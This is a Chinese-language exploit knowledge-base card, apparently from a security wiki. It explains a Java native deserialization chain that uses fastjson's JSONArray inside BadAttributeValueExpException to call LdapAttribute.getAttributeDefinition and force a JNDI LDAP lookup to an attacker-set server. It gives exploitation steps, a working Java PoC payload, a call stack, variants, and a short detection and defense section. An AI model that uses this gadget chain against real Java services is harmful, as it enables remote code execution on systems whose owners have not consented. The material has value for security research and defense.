---
id: web-java-deser-fastjson-jsonarray-ldapattribute-getter-jndi
title: fastjson JSONArray 作原生反序列化 getter 桥触发 LdapAttribute.getAttributeDefinition：BAVE.val 一步打到 LDAP JNDI，无需动态代理链
type: scenario
domain: web
path: web/java/deserialization/jndi
technique: fastjson-jsonarray-bave-ldapattribute-getter-jndi
tags:
- java
- fastjson
- deserialization
- jndi
- ldap
- ldapattribute
- badattributevalueexp
- jsonarray
- getter
- native-deserialization
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1083
  verified_at: '2026-12-12T17:33:04+08:00'
  notes: 已对照原文及全部9张图核对：BAVE.val=JSONArray 经 JSON.toString/toJSONString 反射调 getter、rdn exp//b 拆 head/tail 进入 c_resolveIntermediate_nns→c_lookup、PoC 与调用栈均一致；已删除原文未展示的 c_lookup 行号 1085；sink 后远程类加载原文未完整演示，confidence medium 合理；无赛事/来源字段
url: /docs/web/java/deserialization/jndi/web-java-deser-fastjson-jsonarray-ldapattribute-getter-jndi/
draft: false
kb_aliases:
- JSONArray.toString 触发 LdapAttribute
- BAVE LdapAttribute lookup
- fastjson 原生反序列化 JNDI
- LdapAttribute getSchema c_lookup
- getAttributeDefinition getter 链
---

## 一句话结论

类路径存在 fastjson 时，把 JDK 自带的 `com.sun.jndi.ldap.LdapAttribute` 放进 `JSONArray` 并反射设为 `BadAttributeValueExpException` 的 `val` 字段，原生反序列化 `readObject` 会经 `val.toString()` → `JSON.toJSONString` → fastjson 序列化器反射调用 `getAttributeDefinition()`；该方法内部 `getBaseCtx().getSchema(rdn)` 经 `p_resolveIntermediate → c_resolveIntermediate_nns → c_lookup` 对攻击者 `baseCtxURL` 发起 LDAP 请求，从而在不需要 `@type`、不需要 AutoType、也不需要 Spring 动态代理链的情况下，把任意原生 Java 反序列化入口直接变成 JNDI 注入。

## 原理

- **触发桥**：`BadAttributeValueExpException.readObject` 在默认无 `SecurityManager` 时执行 `val = valObj.toString()`（JDK-8019292 后该行为仍在）；`val` 为 fastjson `JSONArray`（`extends JSON`，复用 `JSON.toString()`）即进入 `toJSONString` 序列化流程。
- **getter 反射调用**：`JSON.toJSONString` → `JSONSerializer.write` → `ListSerializer.write` 遍历数组元素，对非基础类型走 `JavaBeanSerializer.write`（或 ASM 生成的 `ASMSerializer_*.write`），按属性逐个通过 `FieldSerializer.getPropertyValueDirect`/`FieldInfo.get` 反射调用 public 无参 getter——fastjson 的「序列化」语义就是把所有 `getXxx()` 当属性读取，因此 `LdapAttribute.getAttributeDefinition()` 被调用。
- **sink 源码**：`getAttributeDefinition()` 执行 `DirContext var1 = this.getBaseCtx().getSchema(this.rdn); return (DirContext)var1.lookup("AttributeDefinition/" + this.getID());`。`getBaseCtx()` 在实例字段 `baseCtx` 为空时，用 `baseCtxURL` 以 `com.sun.jndi.ldap.LdapCtxFactory` 构造 `InitialDirContext`，即攻击者可控的 LDAP 连接。
- **rdn 的「//」技巧**：`getSchema(Name)` 经 `PartialCompositeDirContext.p_getSchema` → `p_resolveIntermediate` 把 rdn 拆成 head/tail；`rdn` 取 `CompositeName("exp//b")` 这类中间空段名字时，tail（调试器中表现为 `"/b"`）非空，进入 `c_resolveIntermediate_nns(head="exp")` → `c_lookup("exp")`，对 `baseCtxURL` 发起真正的 LDAP 查询；若 rdn 只有单段（tail 为空）则走 `c_getSchema` 分支，不产生 lookup。这就是必须构造 `exp//b` 而非 `exp` 的原因。
- **到达 c_lookup 之后**：即标准 JNDI-LDAP 利用面——恶意 LDAP 服务端返回带 `javaSerializedData` 或 `javaFactoryName`+`javaCodeBase` 的条目，低版本 JDK 远程 codebase 加载执行，高版本改走本地工厂或 `javaSerializedData` 二次反序列化（见 JNDI 目录既有卡）。
- **与既有 `LdapAttribute` sink 卡的差别**：既有卡靠 Spring1 三层动态代理在 `ReflectionUtils.invokeMethod` 中反射调用接口方法到达 getter，要求 sink 方法定义在接口中、classpath 有 spring-core；本链靠 fastjson 序列化器的 getter 调用，没有代理/接口约束，但要求 classpath 有 fastjson 且 `BadAttributeValueExpException`/`JSONArray`/`LdapAttribute` 未被反序列化过滤器拦截。

## 触发条件

- 攻击者可控原生 Java 反序列化入口（`ObjectInputStream.readObject`），能构造完整序列化流。
- classpath 存在 fastjson 1.x（`JSONArray.toString → JSON.toJSONString` 的序列化 getter 行为；原文调试环境未标注 fastjson 版本）。
- JDK 8 含 `com.sun.jndi.ldap.LdapAttribute`（原文 8u65 调试环境），且无 JEP 290 过滤器/resolveClass 黑名单拦截上述三类。
- 目标可达攻击者 LDAP 服务；低版本 JDK 可远程 codebase 直接加载，高版本 JDK 需配本地工厂或 LDAP `javaSerializedData` 二次反序列化。

## 利用步骤

1. 反射实例化 `com.sun.jndi.ldap.LdapAttribute`（原文用反射工具类以 String 构造器创建，attrID 任意）。
2. 反射设置 `baseCtxURL = "ldap://attacker:port"`、`rdn = new CompositeName("exp//b")`（`//` 强制解析路径进入 `c_lookup`）。
3. `JSONArray.add(ldapAttribute)`；`BadAttributeValueExpException bd = new BadAttributeValueExpException(null)` 并反射把 `val` 设为该 JSONArray（原文再放入 HashMap 键位，直接序列化 bd 等价）。
4. `ObjectOutputStream` 序列化后投递给目标 `ObjectInputStream.readObject()`。
5. 目标侧链路：`bd.readObject → JSONArray.toString → JSON.toJSONString → JavaBeanSerializer/ASMSerializer → Method.invoke(getAttributeDefinition) → getSchema(rdn) → c_lookup` → 攻击者 LDAP 收到查询并返回恶意条目 → 远程类加载/二次反序列化 RCE。
6. 调试核对点（原文调用栈）：`BadAttributeValueExpException.readObject:86 → JSON.toString → JSON.toJSONString → ListSerializer.write → JavaBeanSerializer.write → FieldSerializer.getPropertyValueDirect → FieldInfo.get → getAttributeDefinition:207, LdapAttribute`，随后进入 `getSchema → p_getSchema → p_resolveIntermediate → c_resolveIntermediate_nns → c_lookup, LdapCtx`（原文未展示 LdapCtx 侧栈帧行号）。

## PoC

```java
Object ldapAttribute = Reflections.newInstance("com.sun.jndi.ldap.LdapAttribute",
        new Class[]{String.class}, new Object[]{"c"});
Reflections.setFieldValue(ldapAttribute, "baseCtxURL", "ldap://127.0.0.1:1389");
Reflections.setFieldValue(ldapAttribute, "rdn", new CompositeName("exp" + "//b"));

JSONArray jsonArray = new JSONArray();
jsonArray.add(ldapAttribute);

BadAttributeValueExpException bd = new BadAttributeValueExpException(null);
setFieldValue(bd, "val", jsonArray);

byte[] payload = serialize(bd); // 原文外层再套 HashMap{ldapAttribute -> bd}，等价
new ObjectInputStream(new ByteArrayInputStream(payload)).readObject();
```

关键调用栈（原文调试）：

```text
getAttributeDefinition:207, LdapAttribute (com.sun.jndi.ldap)
FieldInfo.get:451, com.alibaba.fastjson.util
FieldSerializer.getPropertyValueDirect:110
JavaBeanSerializer.write:196
ListSerializer.write:126
JSONSerializer.write:275
JSON.toJSONString:799
JSON.toString:793
BadAttributeValueExpException.readObject:86
```

sink 内部继续进入 `getSchema → p_resolveIntermediate → c_resolveIntermediate_nns → c_lookup, LdapCtx`，向 `baseCtxURL` 发出 LDAP 请求。

## 变体与关联

- 同一 sink 的其它触发方式：[[web-java-deser-jndi-ldapattribute-getattributedefinition-sink]]（Spring1 代理链 + ReflectionFactory 实例化，要求接口方法/spring-core）、[[web-java-deser-xstring-pojonode-ldapattribute-javaserializeddata]]（Jackson POJONode/toString 触发）、[[web-java-deser-jdk14-hashmap-treemap-beancomparator-ldapattribute-jndi]]（BeanComparator.compare 触发）。
- 同一 JSONArray/BAVE 桥的其它 sink：[[web-java-deser-fastjson-badattribute-jsonarray-templatesimpl-native-chain]]（TemplatesImpl.getOutputProperties）、[[web-java-deser-fastjson-jsonarray-signedobject-second-order-bridge]]（SignedObject.getObject 二次反序列化）。
- `BadAttributeValueExpException` 被高版本 JDK/黑名单封禁时，可换 HotSwappableTargetSource+XString.equals 等 toString 触发点，见 fastjson 目录 WAF 绕过卡。
- `c_lookup` 之后的利用分支（远程 codebase、本地 BeanFactory、LDAP `javaSerializedData` 二次反序列化）见 JNDI 目录各卡。
- 边界：classpath 无 fastjson、过滤器拦截三类、rdn 未构造出非空 tail（不进入 `c_lookup`）、目标不可达 LDAP 时链不成立。

## 检测与防御

- 反序列化防护用 JEP 290 `ObjectInputFilter` 或 `resolveClass` 白名单，覆盖 `javax.management.BadAttributeValueExpException`、`com.alibaba.fastjson.JSONArray`、`com.sun.jndi.ldap.LdapAttribute`；不要只用少量类的黑名单。
- 监控 `readObject` 调用栈内出现的 `InitialDirContext`/`LdapCtx.c_lookup` 与出站 LDAP/RMI 连接；对 `getSchema`/`getAttributeDefinition` 等 JNDI 属性接口调用告警。
- 依赖治理：服务端对象图不应出现 fastjson `JSONArray`；评估移除/替换 fastjson，或在反序列化入口禁止 fastjson 与原生反序列化共存。
- JDK 升级默认禁远程 codebase 可阻断低版本直打，但不消除 LDAP 外连与本地工厂/二次反序列化路径，需整体收敛 JNDI 使用面。
